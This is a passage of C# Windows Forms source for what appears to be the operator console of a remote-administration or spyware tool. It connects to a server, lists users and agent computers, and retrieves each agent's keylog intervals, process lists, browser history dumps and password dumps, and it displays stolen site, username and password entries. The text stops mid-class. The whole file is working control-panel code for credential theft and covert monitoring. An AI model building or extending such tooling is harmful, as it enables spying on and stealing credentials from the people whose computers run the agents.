using Crypto;
using Google.Protobuf;
using Google.Protobuf.WellKnownTypes;
using Microsoft.VisualBasic;
using Network;
using Serialize_Protobuf_Management;
using System.Drawing;
using System.Linq.Expressions;
using System.Net.Sockets;
using System.Text;
using System.Windows.Forms;
using static System.Windows.Forms.VisualStyles.VisualStyleElement.TaskbarClock;

namespace ServerGUIManagement
{
    public partial class Form1 : Form
    {
        private bool IsInChangeUserInfoState = false;
        private string CurrentUserID = string.Empty;
        private string PageBeforeAgentInfo = "";
        private static string betweenStrings(string text, string start, string end)
        {
            int p1 = text.IndexOf(start) + start.Length;
            int p2 = text.IndexOf(end, p1);

            if (end == "") return (text.Substring(p1));
            else return text.Substring(p1, p2 - p1);
        }

        Socket socket = new Socket(AddressFamily.InterNetwork, SocketType.Stream, ProtocolType.Tcp);
        ClientRSA clientRSA = new ClientRSA();
        MessageFormating MF = new MessageFormating();
        private Net net;
        public Form1()
        {
            Thread.Sleep(5000);
            socket.Connect("localhost", Protocol.Settings.NetworkSettings.AdministrationPort);
            clientRSA.SetPublicKeyFromFile("ObtainedKey\\server_public_key.pem");
            InitializeComponent();
        }

        private void Button_SessonID_Click(object sender, EventArgs e)
        {
            try
            {
                string SessionID = TextBox_SessionID.Text;
                TextBox_SessionID.Enabled = false;
                Button_SessonID.Enabled = false;
                socket.Send(clientRSA.EncryptData(Encoding.UTF8.GetBytes(MF.ConvertToServerReadableMessage(SessionID))));
                socket.ReceiveTimeout = 5000;
                byte[] response = new byte[1024];
                int size = socket.Receive(response);
                if (size > 0)
                {
                    SymmetricKey skey = new SymmetricKey(Encoding.UTF8.GetBytes(SessionID));
                    net = new Net(socket, skey);
                    string decryptedResponse = Encoding.UTF8.GetString(skey.Decrypt(response.Take(size).ToArray()));
                    if (decryptedResponse == "Session ID accepted")
                    {
                        SessionID_errorText.Text = "Session ID accepted. You can now manage the server.";
                        GetIntoLoginScreen();
                    }
                    else
                    {
                        SessionID_errorText.Text = "Session ID rejected. Please try again.";
                        TextBox_SessionID.Enabled = true;
                        Button_SessonID.Enabled = true;
                    }
                }
                else
                {
                    TextBox_SessionID.Enabled = true;
                    Button_SessonID.Enabled = true;
                }
            }
            catch
            {
                SessionID_GroupBox.Enabled = false;
                SessionID_errorText.Text = "Failed to send Session ID. Please try again.";
            }
        }

        public void GetIntoLoginScreen()
        {
            SessionID_GroupBox.Visible = false;
            GroupBox_ManagerLogin.Visible = true;
        }
        public void GetIntoAdminPanel()
        {
            GroupBox_ManagerLogin.Visible = false;
            AdminMainPage_GroupBox.Visible = true;
        }

        public void SetUpAdminPanel()
        {
            net.SendEncryptedStringToServer($"GIVE_STARTUP_INFO");
            string MSG = net.ReceiveDecryptedMessageToString();
            string[] spliter = MSG.Split(Protocol.Delimiters.Program);
            AdminMainPage_Label_NewestVersion.Text = spliter[1];
            AdminMainPage_Label_OverallUsers.Text = spliter[2];
            AdminMainPage_Label_OverallAgents.Text = spliter[3];
            string startupInfo = net.ReceiveDecryptedMessageToString(Protocol.Settings.NetworkSettings.MaxChunkSize);
            spliter = startupInfo.Split("\n");
            AdminMainPage_AllUsers_ListBox.Items.Clear();
            foreach (string line in spliter)
            {
                if (!string.IsNullOrEmpty(line))
                {
                    AdminMainPage_AllUsers_ListBox.Items.Add(line);
                }
            }
            AdminMainPage_AllUsers_ListBox.DoubleClick += (sender, e) =>
            {
                ListBox list = (ListBox)sender;
                if (list.SelectedItem != null)
                {
                    string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", ",");
                    SetUpBasicUserInfoPanel(ID);
                }
            };
            BasicUserInfo_ListBox.DoubleClick += (sender, e) =>
            {
                ListBox list = (ListBox)sender;
                if (list.SelectedItem != null)
                {
                    string ID = list.SelectedItem.ToString();
                    SetUpAgentInfoPanel(ID, true);
                }
            };
            AgentList_ListBox.DoubleClick += (sender, e) =>
            {
                ListBox list = (ListBox)sender;
                if (list.SelectedItem != null)
                {
                    string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", ",");
                    SetUpAgentInfoPanel(ID, false);
                }
            };
        }
        private void SetUpBasicUserInfoPanel(string ID)
        {
            net.SendEncryptedStringToServer($"GIVE_BASIC_USER_INFO{Protocol.Delimiters.Program}{ID}");
            string basicInfoLen = net.ReceiveDecryptedMessageToString();
            byte[] received = net.ReceiveDecryptedMessageToBytes(int.Parse(basicInfoLen));
            CurrentUserID = ID;
            SetUpBasicUserInfoPanel(new userInfoo(received));
        }
        private void SetUpBasicUserInfoPanel(userInfoo info)
        {
            PageBeforeAgentInfo = "UserInfo";
            BasicUserInfo_Label_Username.Text = info.GetUsername();
            BasicUserInfo_Label_FirstName.Text = info.GetFirstName();
            BasicUserInfo_Label_LastName.Text = info.GetLastName();
            BasicUserInfo_Label_CreatedTime.Text = info.GetTimestamp().ToLocalTime().ToLongTimeString();
            BasicUserInfo_RichText.Text = info.GetDescription();
            BasicUserInfo_ListBox.Items.Clear();
            foreach (string ComputerID in info.GetConnectedComputers())
            {
                if (!string.IsNullOrEmpty(ComputerID))
                {
                    BasicUserInfo_ListBox.Items.Add(ComputerID);
                }
            }
            BasicUserInfo_GroupBox.Visible = true;
        }
        private void LoginManager_Button_Click(object sender, EventArgs e)
        {
            if (!string.IsNullOrEmpty(ManagerLogin_Username_TextBox.Text) && !string.IsNullOrEmpty(LoginManager_Password_TextBox.Text))
            {
                if (LoginManager_Password_TextBox.Text.Length >= 6)
                {
                    LoginManager_Button.Enabled = false;
                    string username = ManagerLogin_Username_TextBox.Text;
                    string password = LoginManager_Password_TextBox.Text;
                    ManagerLogin_Username_TextBox.Text = "";
                    LoginManager_Password_TextBox.Text = "";

                    net.SendEncryptedStringToServer($"LOGIN" + Protocol.Delimiters.Program + username + Protocol.Delimiters.Program + password);
                    string response = net.ReceiveDecryptedMessageToString();
                    if (response == "LOGIN_SUCCESS")
                    {
                        LoginManager_Error_Label.Text = "Login successful. You can now manage the server.";
                        // Proceed to the next step in your application
                        SetUpAdminPanel();

                        GetIntoAdminPanel();
                    }
                    else
                    {
                        LoginManager_Error_Label.Text = "Login failed. Please check your username and password, try again.";
                        LoginManager_Button.Enabled = true;
                    }
                }
                else
                {
                    LoginManager_Error_Label.Text = "The Password is too short";
                }
            }
            else
            {
                LoginManager_Error_Label.Text = "One of the feilds is empty";
            }
        }
        private void ClearBasicUserInfoPanel()
        {
            BasicUserInfo_Label_Username.Text = "";
            BasicUserInfo_Label_FirstName.Text = "";
            BasicUserInfo_Label_LastName.Text = "";
            BasicUserInfo_Label_CreatedTime.Text = "";
            BasicUserInfo_RichText.Text = "";
            BasicUserInfo_ListBox.Items.Clear();
            ReturnToUserInfoWithOutChanges();
            CurrentUserID = "";
            BasicUserInfo_GroupBox.Visible = false;
        }
        private void BasicUserInfo_Button_BackToMainPage_Click(object sender, EventArgs e)
        {
            ClearBasicUserInfoPanel();
            SetUpAdminPanel();
            GetIntoAdminPanel();
        }


        private void AllowChangeUserInfo()
        {
            BasicUserInfo_Label_Username.Visible = false;
            BasicUserInfo_Label_FirstName.Visible = false;
            BasicUserInfo_Label_LastName.Visible = false;
            BasicUserInfo_TextBox_ChangeUsername.Text = BasicUserInfo_Label_Username.Text;
            BasicUserInfo_TextBox_ChangeFirstName.Text = BasicUserInfo_Label_FirstName.Text;
            BasicUserInfo_TextBox_ChangeLastName.Text = BasicUserInfo_Label_LastName.Text;
            BasicUserInfo_TextBox_ChangeUsername.Visible = true;
            BasicUserInfo_TextBox_ChangeFirstName.Visible = true;
            BasicUserInfo_TextBox_ChangeLastName.Visible = true;
            BasicUserInfo_RichText.ReadOnly = false;
            IsInChangeUserInfoState = true;
        }
        private void ReturnToUserInfoWithChanges()
        {
            BasicUserInfo_TextBox_ChangeUsername.Visible = false;
            BasicUserInfo_TextBox_ChangeFirstName.Visible = false;
            BasicUserInfo_TextBox_ChangeLastName.Visible = false;
            BasicUserInfo_Label_Username.Text = BasicUserInfo_TextBox_ChangeUsername.Text;
            BasicUserInfo_Label_FirstName.Text = BasicUserInfo_TextBox_ChangeFirstName.Text;
            BasicUserInfo_Label_LastName.Text = BasicUserInfo_TextBox_ChangeLastName.Text;
            BasicUserInfo_Label_Username.Visible = true;
            BasicUserInfo_Label_FirstName.Visible = true;
            BasicUserInfo_Label_LastName.Visible = true;
            BasicUserInfo_RichText.ReadOnly = true;
            IsInChangeUserInfoState = false;
        }
        private void ReturnToUserInfoWithOutChanges()
        {
            BasicUserInfo_TextBox_ChangeUsername.Visible = false;
            BasicUserInfo_TextBox_ChangeFirstName.Visible = false;
            BasicUserInfo_TextBox_ChangeLastName.Visible = false;
            BasicUserInfo_Label_Username.Visible = true;
            BasicUserInfo_Label_FirstName.Visible = true;
            BasicUserInfo_Label_LastName.Visible = true;
            BasicUserInfo_RichText.ReadOnly = true;
            IsInChangeUserInfoState = false;
        }

        private void SendUserChanges()
        {
            if (CurrentUserID != null)
            {
                net.SendEncryptedStringToServer("INCOMING_MESSAGE" + Protocol.Delimiters.Program + "CHANGE_USER_INFO" + Protocol.Delimiters.Program + CurrentUserID);
                net.SendEncryptedLenAndBytesToServer(new ChangeUserInfoo(BasicUserInfo_TextBox_ChangeUsername.Text, BasicUserInfo_TextBox_ChangeFirstName.Text, BasicUserInfo_TextBox_ChangeLastName.Text, BasicUserInfo_RichText.Text).ToByteArray());
            }
        }
        private void BasicUserInfo_Button_Change_Click(object sender, EventArgs e)
        {
            if (IsInChangeUserInfoState)
            {
                SendUserChanges();
                ReturnToUserInfoWithChanges();
            }
            else
            {
                AllowChangeUserInfo();
            }
        }

        private void BasicUserInfo_Button_AddComputer_Click(object sender, EventArgs e)
        {
            if (!string.IsNullOrEmpty(BasicUserInfo_TextBox_AddComputer.Text))
            {
                net.SendEncryptedStringToServer("ADD_CONNECTED_COMPUTER" + Protocol.Delimiters.Program + BasicUserInfo_TextBox_AddComputer.Text + Protocol.Delimiters.Program + CurrentUserID);
                BasicUserInfo_TextBox_AddComputer.Text = "";
                SetUpBasicUserInfoPanel(CurrentUserID);
            }
        }

        private void BasicUserInfo_Button_Remove_Click(object sender, EventArgs e)
        {
            if (BasicUserInfo_ListBox.SelectedItem != null)
            {
                net.SendEncryptedStringToServer("REMOVE_CONNECTED_COMPUTER" + Protocol.Delimiters.Program + BasicUserInfo_ListBox.SelectedItem.ToString() + Protocol.Delimiters.Program + CurrentUserID);
                SetUpBasicUserInfoPanel(CurrentUserID);
            }
        }

        private void ClearAgentListPanel()
        {
            AgentList_TextBox_Search.Text = "";
            AgentList_ListBox.Items.Clear();
        }

        private void GetAgentList()
        {
            net.SendEncryptedStringToServer($"GIVE_AGENT_LIST_INFO");
            int size = int.Parse(net.ReceiveDecryptedMessageToString());
            byte[] received = net.ReceiveDecryptedMessageToBytes(size);
            listInfo = new AgentListInfoo(received);
            AgentList_ListBox.Items.Clear();
            foreach (AgentSingleListInfoo info in listInfo.GetList())
            {
                AgentList_ListBox.Items.Add($"ID: {info.GetComputerID()}, Client: {info.GetClientID()}");
            }
        }

        private void SetupAgentListPanel()
        {
            GetAgentList();
        }
        private void GetIntoAgentListPanel()
        {
            PageBeforeAgentInfo = "AgentList";
            BasicUserInfo_GroupBox.Visible = true;
            AgentList_GroupBox.Visible = true;
        }
        private void AgentList_Button_Back_Click(object sender, EventArgs e)
        {
            ClearAgentListPanel();
            SetUpAdminPanel();
            BasicUserInfo_GroupBox.Visible = false;
            AgentList_GroupBox.Visible = false;
            GetIntoAdminPanel();
        }
        private void AdminMainPage_Button_Refresh_Click(object sender, EventArgs e)
        {
            AdminMainPage_Button_Refresh.Enabled = false;
            net.SendEncryptedStringToServer($"GIVE_STARTUP_INFO");
            string MSG = net.ReceiveDecryptedMessageToString();
            string[] spliter = MSG.Split(Protocol.Delimiters.Program);
            AdminMainPage_Label_NewestVersion.Text = spliter[1];
            AdminMainPage_Label_OverallUsers.Text = spliter[2];
            AdminMainPage_Label_OverallAgents.Text = spliter[3];
            string startupInfo = net.ReceiveDecryptedMessageToString(Protocol.Settings.NetworkSettings.MaxChunkSize);
            spliter = startupInfo.Split("\n");
            AdminMainPage_AllUsers_ListBox.Items.Clear();
            foreach (string line in spliter)
            {
                if (!string.IsNullOrEmpty(line))
                {
                    AdminMainPage_AllUsers_ListBox.Items.Add(line);
                }
            }
            AdminMainPage_Button_Refresh.Enabled = true;
        }
        private AgentListInfoo listInfo;
        private void FilterAgentList(AgentListInfoo listInfo, bool GotFiltered)
        {
            AgentList_ListBox.Items.Clear();
            if (GotFiltered)
            {
                foreach (AgentSingleListInfoo info in listInfo.GetList())
                {
                    if ((AgentList_CheckBox_FilterRequireSupport.Checked == info.IsRequireSupport()) && (AgentList_CheckBox_FilterIsOnline.Checked == info.IsOnline()) && (AgentList_CheckBox_FilterIsOutdated.Checked == (info.GetVersion() == AdminMainPage_Label_NewestVersion.Text)))
                    {
                        AgentList_ListBox.Items.Add($"ID: {info.GetComputerID()}, Client: {info.GetClientID()}");
                    }
                }
            }
            else
            {
                foreach (AgentSingleListInfoo info in listInfo.GetList())
                {
                    AgentList_ListBox.Items.Add($"ID: {info.GetComputerID()}, Client: {info.GetClientID()}");
                }
            }
        }

        private void AdminMainPage_Button_AgentList_Click(object sender, EventArgs e)
        {
            SetupAgentListPanel();
            GetIntoAgentListPanel();
        }

        private void AgentList_CheckBox_FilterRequireSupport_CheckedChanged(object sender, EventArgs e)
        {
            FilterAgentList(listInfo, true);
        }

        private void AgentList_CheckBox_FilterIsOffline_CheckedChanged(object sender, EventArgs e)
        {
            FilterAgentList(listInfo, true);
        }

        private void AgentList_CheckBox_FilterIsOutdated_CheckedChanged(object sender, EventArgs e)
        {
            FilterAgentList(listInfo, true);
        }

        private void AgentList_Button_ResetFilter_Click(object sender, EventArgs e)
        {
            AgentList_TextBox_Search.Text = "";
            AgentList_Button_ResetFilter.Enabled = false;
            AgentList_CheckBox_FilterIsOnline.Checked = false;
            AgentList_CheckBox_FilterIsOutdated.Checked = false;
            AgentList_CheckBox_FilterRequireSupport.Checked = false;
            GetAgentList();
            AgentList_Button_ResetFilter.Enabled = true;
        }

        private void AgentList_Button_Refresh_Click(object sender, EventArgs e)
        {
            AgentList_TextBox_Search.Text = "";
            AgentList_Button_Refresh.Enabled = false;
            AgentList_CheckBox_FilterRequireSupport.Checked = false;
            AgentList_CheckBox_FilterIsOnline.Checked = false;
            AgentList_CheckBox_FilterIsOutdated.Checked = false;
            GetAgentList();
            AgentList_Button_Refresh.Enabled = true;
        }

        private void AgentList_Button_Search_Click(object sender, EventArgs e)
        {
            if (AgentList_TextBox_Search.Text != "")
            {
                GetAgentList();
                List<AgentSingleListInfoo> info = listInfo.GetList();
                if (AgentList_CheckBox_ByClientID.Checked)
                    info.RemoveAll(x => !(x.GetClientID() == AgentList_TextBox_Search.Text));
                else
                    info.RemoveAll(x => !(x.GetComputerID() == AgentList_TextBox_Search.Text));
                listInfo.SetList(info);
                AgentList_CheckBox_FilterRequireSupport.Checked = false;
                AgentList_CheckBox_FilterIsOnline.Checked = false;
                AgentList_CheckBox_FilterIsOutdated.Checked = false;
                FilterAgentList(listInfo, false);
            }
        }
        private void ClearAgentInfoPanel()
        {
            AgentInfo_Label_Name.Text = "";
            AgentInfo_Label_ConnectedClient.Text = "";
            AgentInfo_Label_CurrentVersion.Text = "";
            AgentInfo_Label_ConnectionState.Text = "";
            AgentInfo_RichText_Description.Text = "";
            AgentInfo_RichText_ProblemDescription.Text = "";
            AgentInfo_Label_6.Visible = false;
            AgentInfo_RichText_ProblemDescription.Visible = false;
        }
        private string CurrentAgentID = string.Empty;
        private void SetUpAgentInfoPanel(string ID, bool OpenedFromUserInfo)
        {
            CurrentAgentID = ID;
            net.SendEncryptedStringToServer("GIVE_AGENT_INFO" + Protocol.Delimiters.Program + ID);
            int size = int.Parse(net.ReceiveDecryptedMessageToString());
            byte[] received = net.ReceiveDecryptedMessageToBytes(size);
            AgentSingleInfoo info = new AgentSingleInfoo(received);
            SetUpAgentInfoPanel(info);
            if (OpenedFromUserInfo)
            {
                PageBeforeAgentInfo = "UserInfo";
                AgentList_GroupBox.Visible = true;
                AgentInfo_GroupBox.Visible = true;
            }
            else
            {
                PageBeforeAgentInfo = "AgentList";
                AgentInfo_GroupBox.Visible = true;
            }
        }
        private void SetUpAgentInfoPanel(AgentSingleInfoo info)
        {
            IsInChangeUserInfoState = false;
            PageBeforeAgentInfo = "AgentList";
            AgentInfo_Label_Name.Text = info.GetComputerID();
            AgentInfo_Label_ConnectedClient.Text = info.GetClientID();
            AgentInfo_Label_CurrentVersion.Text = info.GetVersion();
            AgentInfo_Label_ConnectionState.Text = info.IsOnline() ? "Online" : "Offline";
            if (info.IsOnline())
                AgentInfo_Button_Commands.Visible = true;
            AgentInfo_RichText_Description.Text = info.GetDescription();
            if (info.IsRequireSupport())
            {
                AgentInfo_Label_6.Visible = true;
                AgentInfo_RichText_ProblemDescription.Text = info.GetProblemDescription();
                AgentInfo_RichText_ProblemDescription.Visible = true;
            }
            AgentInfo_GroupBox.Visible = true;
        }

        private void AgentInfo_Button_Back_Click(object sender, EventArgs e)
        {
            IsInChangeUserInfoState = false;
            ClearAgentInfoPanel();
            if (PageBeforeAgentInfo == "UserInfo")
            {
                AgentInfo_GroupBox.Visible = false;
                AgentList_GroupBox.Visible = false;
                SetUpBasicUserInfoPanel(CurrentUserID);
            }
            else
            {
                if (PageBeforeAgentInfo == "AgentList")
                {
                    GetIntoAgentListPanel();
                    AgentInfo_GroupBox.Visible = false;
                }
            }
        }

        private void AgentInfo_Button_Change_Click(object sender, EventArgs e)
        {
            if (IsInChangeUserInfoState)
            {
                if (!string.IsNullOrEmpty(AgentInfo_TextBox_ChangeClient.Text))
                {
                    net.SendEncryptedStringToServer("CHANGE_AGENT_CLIENT_ID" + Protocol.Delimiters.Program + CurrentAgentID + Protocol.Delimiters.Program + AgentInfo_TextBox_ChangeClient.Text);
                    AgentInfo_Label_ConnectedClient.Text = AgentInfo_TextBox_ChangeClient.Text;
                }
                AgentInfo_TextBox_ChangeClient.Visible = false; 
                AgentInfo_TextBox_ChangeClient.Text = "";
                AgentInfo_Label_ConnectedClient.Visible = true;
            }
            else
            {
                IsInChangeUserInfoState = true;
                AgentInfo_TextBox_ChangeClient.Visible = true;
                AgentInfo_Label_ConnectedClient.Visible = false;
            }
        }
        private void SetUpMessageSpliterPanel(string MessageType)
        {
            AgentMessageSpliter_ListBox.Items.Clear();
            switch (MessageType)
            {
                case "Messages":
                    AgentMessageSpliter_Label_2.Text = "Condition : ";
                    AgentMessageSpliter_Label_3.Text = "Received Time : ";
                    AgentMessageSpliter_Label_MessageType.Text = "Messages";
                    net.SendEncryptedStringToServer("GIVE_ALL" + Protocol.Delimiters.Program + CurrentAgentID + Protocol.Delimiters.Program + "MESSAGES");
                    int size = int.Parse(net.ReceiveDecryptedMessageToString());
                    byte[] received = net.ReceiveDecryptedMessageToBytes(size);
                    AgentMultipleMessagess info = new AgentMultipleMessagess(received);
                    DisplayMessagesListOnMessageSpliterPanel(info);
                    var messages = info.GetList();
                    AgentMessageSpliter_ListBox.DoubleClick += (sender, e) =>
                    {
                        ListBox list = (ListBox)sender;
                        if (list.SelectedItem != null)
                        {
                            string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", " ");
                            var message = messages.Find(x => x.GetID() == ID);
                            DisplayMessageOnMessageSpliterPanel(message);
                        }
                    };
                    AgentMessageSpliter_ListBox.KeyUp += (sender, e) =>
                    {
                        ListBox list = (ListBox)sender;
                        if (list.SelectedItem != null)
                        {
                            string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", " ");
                            var message = messages.Find(x => x.GetID() == ID);
                            DisplayMessageOnMessageSpliterPanel(message);
                        }
                    };
                    AgentMessageSpliter_ListBox.KeyDown += (sender, e) =>
                    {
                        ListBox list = (ListBox)sender;
                        if (list.SelectedItem != null)
                        {
                            string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", " ");
                            var message = messages.Find(x => x.GetID() == ID);
                            DisplayMessageOnMessageSpliterPanel(message);
                        }
                    };
                    try
                    {
                        var firstMessage = messages.First();
                        DisplayMessageOnMessageSpliterPanel(firstMessage.GetID(), firstMessage.GetCondition(), firstMessage.GetTimestamp().ToDateTime(), firstMessage.GetMessage());
                    }
                    catch
                    {

                    }
                    break;
                case "KeyLog":
                    AgentMessageSpliter_Label_2.Text = "Condition : ";
                    AgentMessageSpliter_Label_3.Text = "Received Time : ";
                    AgentMessageSpliter_Label_MessageType.Text = "Key Log Interval";
                    net.SendEncryptedStringToServer("GIVE_ALL" + Protocol.Delimiters.Program + CurrentAgentID + Protocol.Delimiters.Program + "KEYLOG");
                    size = int.Parse(net.ReceiveDecryptedMessageToString());
                    received = net.ReceiveDecryptedMessageToBytes(size);
                    AgentMultipleKeylogIntervalo infoo = new AgentMultipleKeylogIntervalo(received);
                    DisplayMessagesListOnMessageSpliterPanel(infoo);
                    var keylogs = infoo.GetList();
                    AgentMessageSpliter_ListBox.DoubleClick += (sender, e) =>
                    {
                        ListBox list = (ListBox)sender;
                        if (list.SelectedItem != null)
                        {
                            string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", " ");
                            var message = keylogs.Find(x => x.GetID() == ID);
                            DisplayMessageOnMessageSpliterPanel(message);
                        }
                    };
                    AgentMessageSpliter_ListBox.KeyUp += (sender, e) =>
                    {
                        ListBox list = (ListBox)sender;
                        if (list.SelectedItem != null)
                        {
                            string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", " ");
                            var message = keylogs.Find(x => x.GetID() == ID);
                            DisplayMessageOnMessageSpliterPanel(message);
                        }
                    };
                    AgentMessageSpliter_ListBox.KeyDown += (sender, e) =>
                    {
                        ListBox list = (ListBox)sender;
                        if (list.SelectedItem != null)
                        {
                            string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", " ");
                            var message = keylogs.Find(x => x.GetID() == ID);
                            DisplayMessageOnMessageSpliterPanel(message);
                        }
                    };
                    try
                    {
                        var firstMessage = keylogs.First();
                        DisplayMessageOnMessageSpliterPanel(firstMessage.GetID(), firstMessage.GetCondition(), firstMessage.GetTimestamp().ToDateTime(), firstMessage.GetKeyInterval());
                    }
                    catch
                    {

                    }
                    break;
                case "Process":
                    AgentMessageSpliter_Label_2.Text = "ProcessName : ";
                    AgentMessageSpliter_Label_3.Text = "WorkingTime : ";
                    AgentMessageSpliter_Label_MessageType.Text = "";
                    net.SendEncryptedStringToServer("GIVE_ALL" + Protocol.Delimiters.Program + CurrentAgentID + Protocol.Delimiters.Program + "PROCESS");
                    size = int.Parse(net.ReceiveDecryptedMessageToString());
                    received = net.ReceiveDecryptedMessageToBytes(size);
                    AgentMultipleProcessInfoo infooo = new AgentMultipleProcessInfoo(received);
                    DisplayMessagesListOnMessageSpliterPanel(infooo);
                    var processes = infooo.GetList();
                    AgentMessageSpliter_ListBox.DoubleClick += (sender, e) =>
                    {
                        ListBox list = (ListBox)sender;
                        if (list.SelectedItem != null)
                        {
                            string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", " ");
                            var message = processes.Find(x => x.GetID() == ID);
                            DisplayMessageOnMessageSpliterPanel(message);
                        }
                    };
                    AgentMessageSpliter_ListBox.KeyUp += (sender, e) =>
                    {
                        ListBox list = (ListBox)sender;
                        if (list.SelectedItem != null)
                        {
                            string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", " ");
                            var message = processes.Find(x => x.GetID() == ID);
                            DisplayMessageOnMessageSpliterPanel(message);
                        }
                    };
                    AgentMessageSpliter_ListBox.KeyDown += (sender, e) =>
                    {
                        ListBox list = (ListBox)sender;
                        if (list.SelectedItem != null)
                        {
                            string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", " ");
                            var message = processes.Find(x => x.GetID() == ID);
                            DisplayMessageOnMessageSpliterPanel(message);
                        }
                    };
                    try
                    {
                        var firstMessage = processes.First();
                        DisplayMessageOnMessageSpliterPanel(firstMessage.GetID(), firstMessage.GetProcessName(), $"{firstMessage.GetWorkingTime()}", "");
                    }
                    catch
                    {

                    }
                    break;
                case "HistoryDump":
                    AgentMessageSpliter_Label_2.Text = "Condition : ";
                    AgentMessageSpliter_Label_3.Text = "Received Time : ";
                    AgentMessageSpliter_Label_MessageType.Text = "History Dump Output";
                    net.SendEncryptedStringToServer("GIVE_ALL" + Protocol.Delimiters.Program + CurrentAgentID + Protocol.Delimiters.Program + "HISTORYDUMP");
                    size = int.Parse(net.ReceiveDecryptedMessageToString());
                    received = net.ReceiveDecryptedMessageToBytes(size);
                    AgentMultipleHistoryDumpo infoooo = new AgentMultipleHistoryDumpo(received);
                    DisplayMessagesListOnMessageSpliterPanel(infoooo);
                    var historydumps = infoooo.GetList();
                    AgentMessageSpliter_ListBox.DoubleClick += (sender, e) =>
                    {
                        ListBox list = (ListBox)sender;
                        if (list.SelectedItem != null)
                        {
                            string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", " ");
                            var message = historydumps.Find(x => x.GetID() == ID);
                            DisplayMessageOnMessageSpliterPanel(message);
                        }
                    };
                    AgentMessageSpliter_ListBox.KeyUp += (sender, e) =>
                    {
                        ListBox list = (ListBox)sender;
                        if (list.SelectedItem != null)
                        {
                            string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", " ");
                            var message = historydumps.Find(x => x.GetID() == ID);
                            DisplayMessageOnMessageSpliterPanel(message);
                        }
                    };
                    AgentMessageSpliter_ListBox.KeyDown += (sender, e) =>
                    {
                        ListBox list = (ListBox)sender;
                        if (list.SelectedItem != null)
                        {
                            string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", " ");
                            var message = historydumps.Find(x => x.GetID() == ID);
                            DisplayMessageOnMessageSpliterPanel(message);
                        }
                    };
                    try
                    {
                        var firstMessage = historydumps.First();
                        DisplayMessageOnMessageSpliterPanel(firstMessage.GetID(), firstMessage.GetCondition(), firstMessage.GetTimestamp().ToDateTime(), "Profile : " + firstMessage.GetProfile() + "\n" + "Browser : " + firstMessage.GetBrowser() + "\n" + "Site : " + firstMessage.GetSite());
                    }
                    catch
                    {

                    }
                    break;
                case "PasswordDump":
                    AgentMessageSpliter_Label_2.Text = "";
                    AgentMessageSpliter_Label_3.Text = "";
                    AgentMessageSpliter_Label_Condition.Text = "";
                    AgentMessageSpliter_Label_ReceivedTime.Text = "";
                    AgentMessageSpliter_Label_MessageType.Text = "Password Dump Output";
                    net.SendEncryptedStringToServer("GIVE_ALL" + Protocol.Delimiters.Program + CurrentAgentID + Protocol.Delimiters.Program + "PASSWORDDUMP");
                    size = int.Parse(net.ReceiveDecryptedMessageToString());
                    received = net.ReceiveDecryptedMessageToBytes(size);
                    AgentMultiplePasswordDumpo infooooo = new AgentMultiplePasswordDumpo(received);
                    DisplayMessagesListOnMessageSpliterPanel(infooooo);
                    var passworddumps = infooooo.GetList();
                    AgentMessageSpliter_ListBox.DoubleClick += (sender, e) =>
                    {
                        ListBox list = (ListBox)sender;
                        if (list.SelectedItem != null)
                        {
                            string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", " ");
                            var message = passworddumps.Find(x => x.GetID() == ID);
                            DisplayMessageOnMessageSpliterPanel(message);
                        }
                    };
                    AgentMessageSpliter_ListBox.KeyUp += (sender, e) =>
                    {
                        ListBox list = (ListBox)sender;
                        if (list.SelectedItem != null)
                        {
                            string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", " ");
                            var message = passworddumps.Find(x => x.GetID() == ID);
                            DisplayMessageOnMessageSpliterPanel(message);
                        }
                    };
                    AgentMessageSpliter_ListBox.KeyDown += (sender, e) =>
                    {
                        ListBox list = (ListBox)sender;
                        if (list.SelectedItem != null)
                        {
                            string ID = betweenStrings(list.SelectedItem.ToString(), "ID: ", " ");
                            var message = passworddumps.Find(x => x.GetID() == ID);
                            DisplayMessageOnMessageSpliterPanel(message);
                        }
                    };
                    try
                    {
                        var firstMessage = passworddumps.First();
                        DisplayMessageOnMessageSpliterPanel(firstMessage.GetID(), "", "", "Site: " + firstMessage.GetSite() + "\n" + "Username: " + firstMessage.GetUsername() + "\n" + "Password: " + firstMessage.GetPassword());
                    }
                    catch
                    {

                    }
                    break;
            }
        }
        private void DisplayMessagesListOnMessageSpliterPanel(AgentMultipleMessagess messagess)
        {
            foreach (var Message in messagess.GetList())
            {
                AgentMessageSpliter_ListBox.Items.Add(Message.ToString());
            }
        }
        private void DisplayMessagesListOnMessageSpliterPanel(AgentMultipleKeylogIntervalo messagess)
        {
            foreach (var Message in messagess.GetList())
            {
                AgentMessageSpliter_ListBox.Items.Add(Message.ToString());
            }
        }
        private void DisplayMessagesListOnMessageSpliterPanel(AgentMultipleProcessInfoo messagess)
        {
            foreach (var Message in messagess.GetList())
            {
                AgentMessageSpliter_ListBox.Items.Add(Message.ToString());
            }
        }

        private void DisplayMessagesListOnMessageSpliterPanel(AgentMultipleHistoryDumpo messagess)
        {
            foreach (var Message in messagess.GetList())
            {
                AgentMessageSpliter_ListBox.Items.Add(Message.ToString());
            }
        }

        private void DisplayMessagesListOnMessageSpliterPanel(AgentMultiplePasswordDumpo messagess)
        {
            foreach (var Message in messagess.GetList())
            {
                AgentMessageSpliter_ListBox.Items.Add(Message.ToString());
            }
        }

        private void DisplayMessageOnMessageSpliterPanel(AgentSingleMessagee messagee)
        {
            DisplayMessageOnMessageSpliterPanel(messagee.GetID(), messagee.GetCondition(), messagee.GetTimestamp().ToDateTime(), messagee.GetMessage());
        }
        private void DisplayMessageOnMessageSpliterPanel(AgentSingleKeylogIntervalo messagee)
        {
            DisplayMessageOnMessageSpliterPanel(messagee.GetID(), messagee.GetCondition(), messagee.GetTimestamp().ToDateTime(), messagee.GetKeyInterval());
        }
